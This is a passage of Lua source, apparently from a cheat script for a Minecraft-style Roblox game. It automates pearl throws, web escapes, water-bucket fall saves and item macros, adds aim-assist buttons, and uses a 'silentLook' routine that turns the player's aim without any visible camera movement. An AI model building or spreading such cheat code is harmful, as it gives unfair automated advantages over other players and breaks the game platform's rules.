local wasUsing = Hands.using and true or false
if wasUsing then pcall(Hands.stopUsing, false) end
if Hands.inv.selected ~= job.pearlSlot then
u116_queue.select = job.pearlSlot
job.nextTick = tick + 1
job.phase = 2
return
elseif wasUsing then
job.nextTick = tick + 1
job.phase = 2
return
end
job.nextTick = tick
job.phase = 2
end
if job.phase == 2 then
if tick < job.nextTick then return end
local eye = Controller.eye()
if not eye then
finishPearl(job)
return
end

local vel, airborne = liveState()
job.pts = pearlPath(eye - Vector3.new(0, 0.1, 0), throwDir(plan.yaw, plan.pitch) * K.PEARL_SPEED + inherited(vel, airborne), plan.n)
silentLook(plan.yaw, plan.pitch)
u116_queue.uses = (u116_queue.uses or 0) + 1
job.throwTick = tick
job.phase = 3
elseif job.phase == 3 then
if tick < job.throwTick + 1 then return end
if Hands.inv.selected ~= job.windSlot then u116_queue.select = job.windSlot end
job.phase = 4
elseif job.phase == 4 then
if tick < job.throwTick + plan.d then return end
local eye = Controller.eye()
if not eye then
finishPearl(job)
return
end
local vel, airborne = liveState()
local q = job.pts[plan.n] - eye - inherited(vel, airborne) * (plan.n - plan.d)
if q.Magnitude > 1e-3 then
local unit = q.Unit
silentLook(math.atan2(-unit.X, -unit.Z), math.asin(math.clamp(unit.Y, -1, 1)))
end
u116_queue.uses = (u116_queue.uses or 0) + 1
job.windTick = tick
job.phase = 5
elseif tick >= job.windTick + 2 then
finishPearl(job)
end
end

table.insert(Controller.beforeTick, 1, K.guard("Pearl Catch", onPearlTick))
Log("INFO", "feature registered: Pearl Catch")

local function startPearlCatch(horizontal)
if xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() or not isAlive() then return end
local title = horizontal and "Horizontal Catch" or "Pearl Catch"
if not queueReady(title) then return end
local state = Controller.state
local eye = Controller.eye()
if not state or not eye then return end
local pearlSlot = (findHotbarSlot(isPearlStack))
local windSlot = (findHotbarSlot(isWindStack))
local missing = {}
if not pearlSlot then table.insert(missing, "ender pearl") end
if not windSlot then table.insert(missing, "wind charge") end
if #missing > 0 then
notify(title, "Put " .. table.concat(missing, " and ") .. " in your hotbar!")
return
end
if Hands.cooldownFraction("ender_pearl") > 0 or Hands.cooldownFraction("wind_charge") > 0 then
notify(title, "Wait for the cooldown!")
return
end
local vel, airborne = liveState()
local plan = planCatch(horizontal, eye, vel, airborne, Controller.yaw)
if not plan then
notify(title, horizontal and "No clear path for the pearl here!" or "Something is above you!")
return
end
pearlJob = {plan = plan, pearlSlot = pearlSlot, windSlot = windSlot, prevSlot = Hands.inv.selected, phase = 1}
end



-- ===== Web Escape engine =====
do
local WE = {
job = nil,
nextTry = 0,
lastWarn = 0,
lastThrow = -100,
lastThrowYaw = nil,
throwTick = 0,
}
K.we = WE

local MIN_DIST, MAX_DIST = 6, 15
local PLAYER_CLEAR = 4
local MAX_DROP = 6
local YAW_STEP, PITCH_MIN, PITCH_MAX, PITCH_STEP = 15, -50, 40, 5

local function warnOnce(text)
if os.clock() - WE.lastWarn < 2 then return end
WE.lastWarn = os.clock()
notify("Web Escape", text)
end

local function cellKey(p)
return math.floor(p.X) .. "," .. math.floor(p.Y) .. "," .. math.floor(p.Z)
end

local function selfFeet(state)
local pos = state and state.pos
if typeof(pos) == "Vector3" then return pos end
local eye = Controller.eye()
return eye and (eye - Vector3.new(0, 1.62, 0)) or nil
end

local function inWeb(feet)
local cells = webCells()
if next(cells) == nil then return false end
for _, dy in ipairs({0.1, 0.9, 1.6}) do
if cells[cellKey(feet + Vector3.new(0, dy, 0))] then return true end
end
return false
end

-- a standing spot is web free when no web cell touches the body footprint
local function webFree(cells, p)
if next(cells) == nil then return true end
for _, dx in ipairs({-0.3, 0, 0.3}) do
for _, dz in ipairs({-0.3, 0, 0.3}) do
for _, dy in ipairs({0.05, 1.0}) do
if cells[cellKey(p + Vector3.new(dx, dy, dz))] then return false end
end
end
end
return true
end

local function collectOthers(feet)
local list = {}
for _, t in ipairs(World.targets()) do
if t.feet and t.model ~= LP.Character then
local dx, dz = t.feet.X - feet.X, t.feet.Z - feet.Z
if math.sqrt(dx * dx + dz * dz) <= 40 then
table.insert(list, {
feet = t.feet,
height = tonumber(t.height) or 1.8,
width = tonumber(t.width) or 0.6,
})
end
end
end
return list
end

local function nearestPlayer(p, others)
local best = math.huge
for _, o in ipairs(others) do
local d = math.sqrt((o.feet.X - p.X) ^ 2 + (o.feet.Z - p.Z) ^ 2)
if d < best then best = d end
end
return best
end

-- flies the pearl tick by tick, returns the first solid hit, or nil when it misses, leaves the range or meets a player
local function flyPearl(eye, vel, airborne, feet, yaw, pitch, others, ignorePlayers)
local pos = eye - Vector3.new(0, 0.1, 0)
local v = throwDir(yaw, pitch) * K.PEARL_SPEED + inherited(vel, airborne)
for k = 1, 70 do
local nextPos = pos + v
local seg = nextPos - pos
local len = seg.Magnitude
if len < 1e-6 then return nil end
local dir = seg / len
if not ignorePlayers then
for _, o in ipairs(others) do
local hd = World.rayBox(pos, dir, o.feet, o.height, 0, o.width)
if hd and hd <= len then return nil end
end
end
local hit = World.blockRay(pos, dir, len, {"Solid"})
if hit then return hit, k end
pos = nextPos
v = Vector3.new(v.X * 0.99, v.Y * 0.99 - 0.03, v.Z * 0.99)
local hx, hz = pos.X - feet.X, pos.Z - feet.Z
if math.sqrt(hx * hx + hz * hz) > MAX_DIST + 3 or pos.Y < feet.Y - 30 then return nil end
end
return nil
end

-- where the player ends up after the pearl hit, and whether that spot is safe
local function judgeLanding(hit, feet, others, cells)
local normal = hit.normal or Vector3.new(0, 1, 0)
local impact = hit.pos
local isFloor = normal.Y > 0.5
local spot
if isFloor then
spot = impact + Vector3.new(0, 0.02, 0)
elseif normal.Y < -0.5 then
spot = impact + Vector3.new(0, -1.9, 0)
else
spot = impact + normal * 0.35
end
local hdx, hdz = spot.X - feet.X, spot.Z - feet.Z
local dist = math.sqrt(hdx * hdx + hdz * hdz)
if dist < MIN_DIST or dist > MAX_DIST then return nil end
if World.blockRay(spot, Vector3.new(0, 1, 0), 1.75, {"Solid"}) then return nil end
local floorHit = World.blockRay(spot + Vector3.new(0, 0.4, 0), Vector3.new(0, -1, 0), 10, {"Solid"})
if not floorHit then return nil end
local stand = Vector3.new(spot.X, floorHit.pos.Y, spot.Z)
if spot.Y - stand.Y > MAX_DROP then return nil end
if World.blockRay(stand + Vector3.new(0, 0.05, 0), Vector3.new(0, 1, 0), 1.75, {"Solid"}) then return nil end
if not webFree(cells, spot) or not webFree(cells, stand) then return nil end
local near = math.min(nearestPlayer(spot, others), nearestPlayer(stand, others))
if near < PLAYER_CLEAR then return nil end
return {dist = dist, floor = isFloor, near = near, spot = spot}
end

function WE.plan()
local state = Controller.state
local eye = Controller.eye()
if not state or not eye then return nil, "No position yet!" end
local feet = selfFeet(state)
if not feet then return nil, "No position yet!" end
local vel, airborne = liveState()
local others = collectOthers(feet)
local cells = webCells()
local recentFail = os.clock() - WE.lastThrow < 4 and WE.lastThrowYaw or nil
for pass = 1, 2 do
local best, bestScore = nil, math.huge
for yawDeg = 0, 360 - YAW_STEP, YAW_STEP do
local yaw = math.rad(yawDeg)
local skip = false
if recentFail then
local diff = math.abs((yawDeg - math.deg(recentFail) + 180) % 360 - 180)
if diff < 20 then skip = true end
end
if not skip then
for pitchDeg = PITCH_MIN, PITCH_MAX, PITCH_STEP do
local pitch = math.rad(pitchDeg)
local hit, ticks = flyPearl(eye, vel, airborne, feet, yaw, pitch, others, pass == 2)
if hit then
local info = judgeLanding(hit, feet, others, cells)
if info then
local score = info.dist + (info.floor and 0 or 1.5) + ticks * 0.05 + math.max(0, 8 - info.near) * 0.2
if score < bestScore then
bestScore = score
best = {yaw = yaw, pitch = pitch, dist = info.dist, spot = info.spot}
end
end
end
end
end
end
if best then return best end
end
return nil, "No safe spot to pearl to!"
end

local function busy()
return xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob
or K.sideJob() or K.elyTarget or WE.job
end

function WE.begin(manual)
if busy() or not isAlive() or not u116_queue then return end
if not queueReady("Web Escape") then return end
local pearlSlot = findHotbarSlot(isPearlStack)
if not pearlSlot then
warnOnce("Put an ender pearl in your hotbar!")
WE.nextTry = os.clock() + 2
return
end
local okCd, frac = pcall(Hands.cooldownFraction, "ender_pearl")
if okCd and type(frac) == "number" and frac > 0 then
if manual then warnOnce("Wait for the pearl cooldown!") end
WE.nextTry = os.clock() + 0.25
return
end
local plan, why = WE.plan()
if not plan then
warnOnce(why)
WE.nextTry = os.clock() + 1.5
return
end
WE.job = {phase = 1, slot = pearlSlot, prevSlot = Hands.inv.selected}
end

function WE.press()
local cart = carts.webesc
if not cart or not cart.on then return end
if K.webEscMethod ~= "Button" then
warnOnce("Smart Escape works by itself. Set the method to Button to use the key or button.")
return
end
WE.begin(true)
end
carts.webesc.start = WE.press

local function finishEscape(job)
if u116_queue and job.prevSlot and Hands.inv.selected ~= job.prevSlot then
u116_queue.select = job.prevSlot
end
WE.job = nil
WE.nextTry = os.clock() + 1.2
end

local function onWebEscapeTick(state)
local job = WE.job
local tick = Controller.tickCount
if job then
if not state or not isAlive() or not u116_queue then
finishEscape(job)
return
end
if job.phase == 1 then
if Hands.using then pcall(Hands.stopUsing, false) end
if Hands.inv.selected ~= job.slot then
u116_queue.select = job.slot
job.nextTick = tick + 2
else
job.nextTick = tick
end
job.phase = 2
elseif job.phase == 2 then
if tick < job.nextTick then return end
local plan, why = WE.plan()
if not plan then
warnOnce(why)
finishEscape(job)
return
end
silentLook(plan.yaw, plan.pitch)
u116_queue.uses = (tonumber(u116_queue.uses) or 0) + 1
WE.lastThrow = os.clock()
WE.lastThrowYaw = plan.yaw
WE.throwTick = tick
job.phase = 3
elseif tick >= WE.throwTick + 2 then
finishEscape(job)
end
return
end
local cart = carts.webesc
if not cart or not cart.on or K.webEscMethod ~= "Smart Escape" then return end
if not state or not isAlive() or not u116_queue then return end
if os.clock() < WE.nextTry or busy() then return end
local feet = selfFeet(state)
if not feet or not inWeb(feet) then return end
WE.begin(false)
end

table.insert(Controller.beforeTick, 1, K.guard("Web Escape", onWebEscapeTick))
Log("INFO", "feature registered: Web Escape")
end

K.CLUTCH_EQUIP_TICKS = 25
K.clutchLastWarn = 0
K.clutchCooldownUntil = 0

local clutchHist = {pos = nil, tick = nil, peakY = 0}
local CLUTCH_CORNERS = {{0, 0}, {0.3, 0.3}, {-0.3, 0.3}, {0.3, -0.3}, {-0.3, -0.3}}

local function isWaterBucket(stack)
return type(stack) == "table" and stack.id == "water_bucket"
end

local function isEmptyBucket(stack)
if type(stack) ~= "table" or type(stack.id) ~= "string" then return false end
local id = stack.id
return id:find("bucket", 1, true) ~= nil and id:find("water", 1, true) == nil
and id:find("lava", 1, true) == nil and id:find("milk", 1, true) == nil
end


local function predictLanding(pos, dx, dy, dz, maxSteps)
local x, y, z = pos.X, pos.Y, pos.Z
local vy, hx, hz = (dy - 0.08) * 0.98, dx * 0.91, dz * 0.91
for k = 1, maxSteps do
local step = Vector3.new(hx, vy, hz)
local len = step.Magnitude
if len > 1e-6 then
local dir = step.Unit
local best, bestDist = nil, math.huge
for _, off in ipairs(CLUTCH_CORNERS) do
local hit = World.blockRay(Vector3.new(x + off[1], y, z + off[2]), dir, len, {"Solid"})
if hit and hit.normal and hit.normal.Y > 0.5 and hit.dist > 0.001 and hit.pos.Y <= y + 0.02 and hit.dist < bestDist then
best, bestDist = hit, hit.dist
end
end
if best then return {ticks = k, cell = best.cell, y = best.pos.Y} end
end
x, y, z = x + hx, y + vy, z + hz
vy = (vy - 0.08) * 0.98
hx, hz = hx * 0.91, hz * 0.91
end
return nil
end


local function clutchAimPoint(eye, cell)
local base = cell + Vector3.new(0.5, 1, 0.5)
local best, bestDist = nil, math.huge
for _, o in ipairs({{0, 0}, {0.25, 0}, {-0.25, 0}, {0, 0.25}, {0, -0.25}, {0.25, 0.25}, {-0.25, 0.25}, {0.25, -0.25}, {-0.25, -0.25}, {0.4, 0}, {-0.4, 0}, {0, 0.4}, {0, -0.4}, {0.45, 0.45}, {-0.45, 0.45}, {0.45, -0.45}, {-0.45, -0.45}}) do
local point = base + Vector3.new(o[1], 0, o[2])
local delta = point - eye
local dist = delta.Magnitude
if dist > 1e-4 and dist < bestDist then
local hit = World.blockRay(eye, delta.Unit, dist + 0.6, {"Solid"})
if hit and hit.cell == cell and hit.normal and hit.normal.Y > 0.5 then best, bestDist = point, dist end
end
end
if best then return best, bestDist end
return base, (base - eye).Magnitude
end

local function clutchLook(eye, point)
local delta = point - eye
if delta.Magnitude > 1e-4 then
local unit = delta.Unit
silentLook(math.atan2(-unit.X, -unit.Z), math.asin(math.clamp(unit.Y, -0.999, 0.999)))
end
end


local function groundBelow(pos)
local origin = pos
for _ = 1, 4 do
local hit = World.blockRay(origin, Vector3.new(0, -1, 0), 160, {"Solid"})
if not hit then return nil end
if hit.dist > 0.01 then return hit end
origin = Vector3.new(origin.X, hit.cell.Y - 0.001, origin.Z)
end
return nil
end

local function finishClutch(job)
if u116_queue and job.prevSlot and Hands.inv.selected ~= job.prevSlot then u116_queue.select = job.prevSlot end
clutchJob = nil
K.clutchCooldownUntil = os.clock() + 1
end

local function onClutchTick(state)
local job = clutchJob
if not K.clutchOn or K.farmOn or not state or not isAlive() or not u116_queue then
clutchHist.pos = nil
if job then finishClutch(job) end
return
end
local tick = Controller.tickCount
local pos = Vector3.new(state.pos.X, state.pos.Y, state.pos.Z)
local prev, prevTick = clutchHist.pos, clutchHist.tick
clutchHist.pos, clutchHist.tick = pos, tick
if not prev or prevTick ~= tick - 1 then
clutchHist.peakY = pos.Y
return
end
local d = pos - prev
local grounded = math.abs(d.Y) < 1e-4
if d.Y > -1e-4 then clutchHist.peakY = pos.Y end

if job then
local stack = hotbarAt(job.slot)
if isEmptyBucket(stack) then job.confirmed = true end
job.groundTicks = grounded and (job.groundTicks + 1) or 0
if job.groundTicks >= 1 and not job.landedTick then job.landedTick = tick end
if tick - job.startTick > 300 then
finishClutch(job)
return
end
if job.landedTick then

if not job.placed or not job.cell then
if job.groundTicks >= 2 then finishClutch(job) end
return
end
if (job.confirmed and isWaterBucket(stack)) or tick - job.landedTick > 60 then
finishClutch(job)
return
end
if job.confirmed and isEmptyBucket(stack) and job.scoops < 4 and tick - job.lastScoop >= 4 then
local eye = Controller.eye()
if eye then
local point = job.cell + Vector3.new(0.5, 1.4, 0.5)
if (point - eye).Magnitude <= K.CLUTCH_REACH then
clutchLook(eye, point)
u116_queue.uses = (u116_queue.uses or 0) + 1
job.scoops = job.scoops + 1
job.lastScoop = tick
end
end
end
return
end
end
if grounded or d.Y > -0.07 then return end
local char = LP.Character
if char and char:GetAttribute("Gliding") == true then return end
if not job and os.clock() < K.clutchCooldownUntil then return end


local down = groundBelow(pos)
if not down then return end
local height = pos.Y - down.pos.Y
local vy, dropped, kEst = (d.Y - 0.08) * 0.98, 0, 99
for k = 1, 60 do
dropped = dropped - vy
if dropped >= height then kEst = k break end
vy = (vy - 0.08) * 0.98
end
if kEst > K.CLUTCH_EQUIP_TICKS then return end

-- [PERF] exact early-out: predictLanding can never land lower than the physics lowest point after kEst + 2 ticks
if not job then
local lowVy, lowDrop = (d.Y - 0.08) * 0.98, 0
for _ = 1, kEst + 2 do
lowDrop = lowDrop - lowVy
lowVy = (lowVy - 0.08) * 0.98
end
if clutchHist.peakY - (pos.Y - lowDrop) + 0.06 < K.clutchBlocks then return end
end

local landing = predictLanding(pos, d.X, d.Y, d.Z, kEst + 2) or {ticks = kEst, cell = down.cell, y = down.pos.Y}
if not job and clutchHist.peakY - landing.y + 0.05 < K.clutchBlocks then return end

if not job then
local slot = (findHotbarSlot(isWaterBucket))
if not slot then
if os.clock() - K.clutchLastWarn > 3 then
K.clutchLastWarn = os.clock()
notify("Water Bucket Clutch", "Put a water bucket in your hotbar!")
end
return
end

if xbowJob then finishXbow(xbowJob) end
if shieldJob then finishShield(shieldJob) end
if gapJob then finishGap(gapJob) end
if webJob then finishWeb(webJob) end
if maceJob then K.finishMace(maceJob) end
if pearlJob then finishPearl(pearlJob) end
job = {slot = slot, prevSlot = Hands.inv.selected, groundTicks = 0, startTick = tick, placed = false,
confirmed = false, attempts = 0, scoops = 0, lastScoop = -10, lastSelect = -10}
clutchJob = job
Input.setVirtual("use", false)
if Hands.using then pcall(Hands.stopUsing, false) end
end


if job.placed then return end


local selected = Hands.inv.selected == job.slot
if not selected and tick - job.lastSelect >= 12 then
u116_queue.select = job.slot
job.lastSelect = tick
end
if not selected and tick - job.lastSelect < 2 then return end

local eye = Controller.eye()
if not eye then return end
local point, dist = clutchAimPoint(eye, landing.cell)
if dist > K.CLUTCH_REACH then return end
clutchLook(eye, point)
u116_queue.uses = (u116_queue.uses or 0) + 1
job.placed = true
job.placeTick = tick
job.attempts = job.attempts + 1
job.cell = landing.cell
end

table.insert(Controller.beforeTick, 1, K.guard("Water Clutch", onClutchTick))
Log("INFO", "feature registered: Water Clutch")

carts.xbow.start = startXbowCart
carts.xbow.gui, carts.xbow.btn = makeFloatBtn("XBOW CART", startXbowCart, -350, function() return carts.xbow.locked end)
carts.xbow.btn.TextSize = 11
carts.xbow.btn.TextWrapped = true

carts.insta.start = startInstaCart
carts.insta.gui, carts.insta.btn = makeFloatBtn("INSTA CART", startInstaCart, -750, function() return carts.insta.locked end)
carts.insta.btn.TextSize = 11
carts.insta.btn.TextWrapped = true

carts.web.start = startAutoWeb
carts.web.gui, carts.web.btn = makeFloatBtn("AUTO WEB", startAutoWeb, -550, function() return carts.web.locked end)
carts.web.btn.TextSize = 11
carts.web.btn.TextWrapped = true

carts.pearl.start = function() startPearlCatch(false) end
carts.pearl.gui, carts.pearl.btn = makeFloatBtn("PEARL CATCH", carts.pearl.start, -350, function() return carts.pearl.locked end, 0.7)
carts.pearl.btn.TextSize = 11
carts.pearl.btn.TextWrapped = true

carts.horizontal.start = function() startPearlCatch(true) end
carts.horizontal.gui, carts.horizontal.btn = makeFloatBtn("HORIZ CATCH", carts.horizontal.start, -550, function() return carts.horizontal.locked end, 0.7)
carts.horizontal.btn.TextSize = 11
carts.horizontal.btn.TextWrapped = true

carts.ely.start = K.elyToggle
carts.ely.gui, carts.ely.btn = makeFloatBtn("ELY MACE", K.elyToggle, -750, function() return carts.ely.locked end, 0.7)
carts.ely.btn.TextSize = 11
carts.ely.btn.TextWrapped = true
if K.elyTarget then carts.ely.btn.Text = "ELY: ON" end

carts.trident.start = K.tmStart
carts.trident.canShow = function() return UserInputService.TouchEnabled end
carts.trident.gui, carts.trident.btn = makeFloatBtn("TRIDENT MACE", K.tmStart, -350, function() return carts.trident.locked end, 0.3)
carts.trident.btn.TextSize = 11
carts.trident.btn.TextWrapped = true

carts.inf.gui, carts.inf.btn = makeFloatBtn("BOOST", carts.inf.start, -150, function() return carts.inf.locked end, 0.3)
carts.inf.btn.TextSize = 11

carts.lunge.start = K.startLunge
carts.lunge.gui, carts.lunge.btn = makeFloatBtn("LUNGE", K.startLunge, -150, function() return carts.lunge.locked end)
carts.lunge.btn.TextSize = 11
carts.lunge.btn.TextWrapped = true

carts.spear.start = K.spearToggle
carts.spear.canShow = function() return UserInputService.TouchEnabled end
carts.spear.gui, carts.spear.btn = makeFloatBtn("ELY SPEAR", K.spearToggle, -350, function() return carts.spear.locked end, 0.1)
carts.spear.btn.TextSize = 11
carts.spear.btn.TextWrapped = true
if K.spearTarget then carts.spear.btn.Text = "SPEAR: ON" end


carts.aim.gui, carts.aim.btn = makeFloatBtn("AIM ASSIST", carts.aim.start, -550, function() return carts.aim.locked end, 0.3)
carts.aim.btn.TextSize = 11
carts.aim.btn.TextWrapped = true
carts.firework.gui, carts.firework.btn = makeFloatBtn("FIREWORK", carts.firework.start, -750, function() return carts.firework.locked end, 0.3)
carts.firework.btn.TextSize = 11
carts.firework.btn.TextWrapped = true
carts.webesc.gui, carts.webesc.btn = makeFloatBtn("WEB ESCAPE", carts.webesc.start, -150, function() return carts.webesc.locked end, 0.1)
carts.webesc.btn.TextSize = 11
carts.webesc.btn.TextWrapped = true
carts.potion.start = K.throwSelectedPotions
carts.potion.gui, carts.potion.btn = makeFloatBtn("POTION", K.throwSelectedPotions, -150, function() return carts.potion.locked end, 0.7)
carts.potion.btn.TextSize = 11
carts.potion.btn.TextWrapped = true
K.potionGui, K.potionBtn = carts.potion.gui, carts.potion.btn
K.applyButtons()

-- ===== Macros (Macros tab) =====
K.macroOk, K.macroErr = pcall(function()
local MAX_MACROS = 12
local MAX_NAME = 10
local NONE_ITEM = "Select an item..."
local NONE_ACTION = "Select an action..."
local NONE_MACRO = "No macros yet"
local ACT_ATTACK = "Attack"
local ACT_USE = "Use"
local ACT_HOLD = "Use (hold until finished)"
local ACT_CHARGE = "Charge and release"

local RESERVED = {}
for _, keyName in ipairs({"W", "A", "S", "D", "Space", "LeftShift", "RightShift", "LeftControl", "E", "Q", "Tab", "T", "Slash", "Return",
"One", "Two", "Three", "Four", "Five", "Six", "Seven", "Eight", "Nine"}) do
local okKey, code = pcall(function() return Enum.KeyCode[keyName] end)
if okKey and code then RESERVED[code] = keyName end
end

local S = {
on = false, macros = {}, nextId = 1, selectedId = nil,
item = nil, action = nil, after = nil, nameText = "",
busy = false, running = false, alive = true,
captureId = nil, captureStamp = 0, hotbar = {}, hotbarSig = "",
}
K.macroState = S

local stored = loadFromFile("macros")
if type(stored) == "table" then
S.on = stored.on == true
S.nextId = tonumber(stored.nextId) or 1
local usedIds, usedNames = {}, {}
for _, raw in ipairs(type(stored.list) == "table" and stored.list or {}) do
if type(raw) == "table" and type(raw.name) == "string" and type(raw.item) == "string"
and type(raw.action) == "string" and type(raw.after) == "string" and #S.macros < MAX_MACROS then
local id = tonumber(raw.id)
if not id or usedIds[id] then id = S.nextId end
local name = raw.name:sub(1, MAX_NAME)
if not usedNames[name:lower()] and name ~= "" then
usedIds[id] = true
usedNames[name:lower()] = true
if id >= S.nextId then S.nextId = id + 1 end
local macro = {id = id, name = name, item = raw.item, action = raw.action, after = raw.after,
btnOn = raw.btnOn == true, locked = raw.locked == true}
if type(raw.keyName) == "string" then
local okKey, code = pcall(function() return Enum.KeyCode[raw.keyName] end)
if okKey and code then macro.key = code end
end
table.insert(S.macros, macro)
end
end
end
end

local function save()
local list = {}
for _, m in ipairs(S.macros) do
table.insert(list, {id = m.id, name = m.name, item = m.item, action = m.action, after = m.after,
keyName = m.key and m.key.Name or nil, btnOn = m.btnOn == true, locked = m.locked == true})
end
pcall(saveToFile, "macros", {on = S.on, nextId = S.nextId, list = list})
end

local function macroById(id)
for _, m in ipairs(S.macros) do
if m.id == id then return m end
end
return nil
end

local function selected()
return S.selectedId and macroById(S.selectedId) or nil
end

local function trim(text)
text = tostring(text or "")
text = text:gsub("^%s+", "")
text = text:gsub("%s+$", "")
return text
end

local function prettify(text)
local s = tostring(text or ""):gsub("_", " ")
s = s:gsub("(%a)(%w*)", function(a, b) return a:upper() .. b end)
return s
end

local function keyOf(stack)
if type(stack) ~= "table" or type(stack.id) ~= "string" then return nil end
local key = stack.id
if stack.potion ~= nil and type(stack.potion) ~= "table" then key = key .. ":" .. tostring(stack.potion) end
return key
end

local function idOfKey(key)
return (tostring(key):match("^([^:]+)")) or tostring(key)
end

local function nameOfKey(key)
local id, variant = tostring(key):match("^([^:]+):?(.*)$")
local name = prettify(id or key)
if variant and variant ~= "" then name = name .. " (" .. prettify(variant) .. ")" end
return name
end

local function hotbarList()
local list, seen = {}, {}
for i = 1, 9 do
local key = keyOf(hotbarAt(i))
if key and not seen[key] then
seen[key] = true
table.insert(list, {key = key, slot = i, label = nameOfKey(key) .. " (slot " .. i .. ")"})
end
end
return list
end

local function findSlot(key)
for i = 1, 9 do
if keyOf(hotbarAt(i)) == key then return i end
end
return nil
end

local HOLD_WORDS = {"apple", "bread", "steak", "beef", "porkchop", "mutton", "chicken", "cod", "salmon", "carrot", "potato",
"cookie", "melon", "berries", "stew", "soup", "pie", "milk", "honey", "chorus", "kelp", "shield"}

local function actionsFor(key)
local id = idOfKey(key):lower()
local list = {ACT_ATTACK, ACT_USE}
local hold = id == "potion"
if not hold and not id:find("splash", 1, true) and not id:find("lingering", 1, true) then
for _, word in ipairs(HOLD_WORDS) do
if id:find(word, 1, true) then hold = true break end
end
end
if hold then table.insert(list, ACT_HOLD) end
if id == "bow" or id == "crossbow" or id == "trident" then table.insert(list, ACT_CHARGE) end
return list
end

local function validAction(key, action)
for _, a in ipairs(actionsFor(key)) do
if a == action then return true end
end
return false
end

local function ownUsing()
local char = LP.Character
local using = char and char:GetAttribute("Using")
return type(using) == "string" and using ~= ""
end

local function selectSlot(slot)
if Hands.inv.selected == slot then return end
if type(Hands.select) == "function" then
Hands.select(slot)
elseif u116_queue then
u116_queue.select = slot
end
waitFor(function() return Hands.inv.selected == slot end, 0.5)
end

local function perform(action)
if action == ACT_ATTACK then
Input.setVirtual("attack", true)
task.wait(0.06)
Input.setVirtual("attack", false)
elseif action == ACT_USE then
Input.setVirtual("use", true)
task.wait(0.08)
Input.setVirtual("use", false)
elseif action == ACT_CHARGE then
Input.setVirtual("use", true)
task.wait(1.2)
Input.setVirtual("use", false)
task.wait(0.1)
elseif action == ACT_HOLD then
local start = os.clock()
local sawUsing = false
while S.alive and os.clock() - start < 3.5 do
Input.setVirtual("use", true)
local using = ownUsing()
if using then sawUsing = true end
if sawUsing and not using then break end
if not sawUsing and os.clock() - start > 0.6 then break end
if not isAlive() then break end
task.wait(0.05)
end
Input.setVirtual("use", false)
end
end

local runMacro
runMacro = function(id)
local m = macroById(id)
if not m then return end
if not S.on then notify("Macros", "Turn macros on first!") return end
if S.running or not isAlive() then return end
if xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() then return end
if not (Hands and Hands.inv) then return end
local slotA, slotB = findSlot(m.item), findSlot(m.after)
if not slotA then notify("Macros", "Put " .. nameOfKey(m.item) .. " in your hotbar!") return end
if not slotB then notify("Macros", "Put " .. nameOfKey(m.after) .. " in your hotbar!") return end
S.running = true
local ok, err = pcall(function()
if Hands.using then pcall(Hands.stopUsing, false) end
selectSlot(slotA)
task.wait(0.06)
perform(m.action)
end)
pcall(Input.setVirtual, "use", false)
pcall(Input.setVirtual, "attack", false)
local back = findSlot(m.after) or slotB
pcall(selectSlot, back)
S.running = false
if not ok then Log("ERROR", "macro '" .. m.name .. "' failed: " .. tostring(err)) end
end

local function applyButtonState(m)
if m.gui then m.gui.Enabled = (S.on and m.btnOn == true) and true or false end
end

local function buildButton(m, index)
local prev = K.floatReg[m.name]
local col = (index - 1) % 5
local row = math.floor((index - 1) / 5)
local gui, btn = makeFloatBtn(m.name, function() runMacro(m.id) end, -150 - col * 100, function() return m.locked end, math.max(0.1, 0.86 - row * 0.12))
K.floatReg[m.name] = prev
K.floatReg["Macro#" .. m.id] = {gui = gui, btn = btn}
btn.TextSize = 11
btn.TextWrapped = true
m.gui, m.btn = gui, btn
applyButtonState(m)
end

-- ===== UI =====
local tab = K.macrosTab
local refreshMacroDropdown, refreshItemDropdowns, refreshActionDropdown, syncSelected

local function setEl(el, value)
pcall(function() el:Set(value) end)
end

local function updateKeyLabel()
local m = selected()
if S.keyEl then
pcall(function() S.keyEl:SetDesc("Press here! Current: " .. (m and m.key and m.key.Name or "none")) end)
end
end

syncSelected = function()
local m = selected()
S.busy = true
if S.btnEl then setEl(S.btnEl, m and m.btnOn or false) end
if S.lockEl then setEl(S.lockEl, m and m.locked or false) end
S.busy = false
updateKeyLabel()
end

refreshMacroDropdown = function()
local values = {}
for _, m in ipairs(S.macros) do table.insert(values, m.name) end
if #values == 0 then values = {NONE_MACRO} end
if S.selectedId and not selected() then S.selectedId = nil end
if not S.selectedId and S.macros[1] then S.selectedId = S.macros[1].id end
local keep = S.selectedId
S.busy = true
pcall(function() S.macroEl:Refresh(values) end)
local m = selected()
pcall(function() S.macroEl:Select(m and m.name or NONE_MACRO) end)
S.busy = false
S.selectedId = keep
syncSelected()
end

refreshActionDropdown = function()
local values = {NONE_ACTION}
if S.item then
for _, a in ipairs(actionsFor(S.item)) do table.insert(values, a) end
end
if S.action and not (S.item and validAction(S.item, S.action)) then S.action = nil end
local keep = S.action
S.busy = true
pcall(function() S.actionEl:Refresh(values) end)
pcall(function() S.actionEl:Select(keep or NONE_ACTION) end)
S.busy = false
S.action = keep
end

refreshItemDropdowns = function(force)
local parts = {}
for i = 1, 9 do parts[i] = tostring(keyOf(hotbarAt(i)) or "-") end
local sig = table.concat(parts, "|")
if not force and sig == S.hotbarSig then return end
S.hotbarSig = sig
S.hotbar = hotbarList()
local values = {NONE_ITEM}
for _, e in ipairs(S.hotbar) do table.insert(values, e.label) end
local function labelFor(key)
for _, e in ipairs(S.hotbar) do
if e.key == key then return e.label end
end
return nil
end
if S.item and not labelFor(S.item) then S.item = nil end
if S.after and not labelFor(S.after) then S.after = nil end
local keepItem, keepAfter = S.item, S.after
S.busy = true
pcall(function() S.itemEl:Refresh(values) end)
pcall(function() S.itemEl:Select(keepItem and labelFor(keepItem) or NONE_ITEM) end)
pcall(function() S.afterEl:Refresh(values) end)
pcall(function() S.afterEl:Select(keepAfter and labelFor(keepAfter) or NONE_ITEM) end)
S.busy = false
S.item, S.after = keepItem, keepAfter
refreshActionDropdown()
end

local function keyFromLabel(option)
if type(option) == "table" then option = option[1] end
if type(option) ~= "string" then return nil end
for _, e in ipairs(S.hotbar) do
if e.label == option then return e.key end
end
return nil
end

local function validateBuild(exclude)
local list = hotbarList()
if #list == 0 then return nil, "Your hotbar is empty!" end
if not S.item then return nil, "Pick the hotbar item to switch to first!" end
if not S.action then return nil, "Pick an action first!" end
if not S.after then return nil, "Pick the item to switch back to first!" end
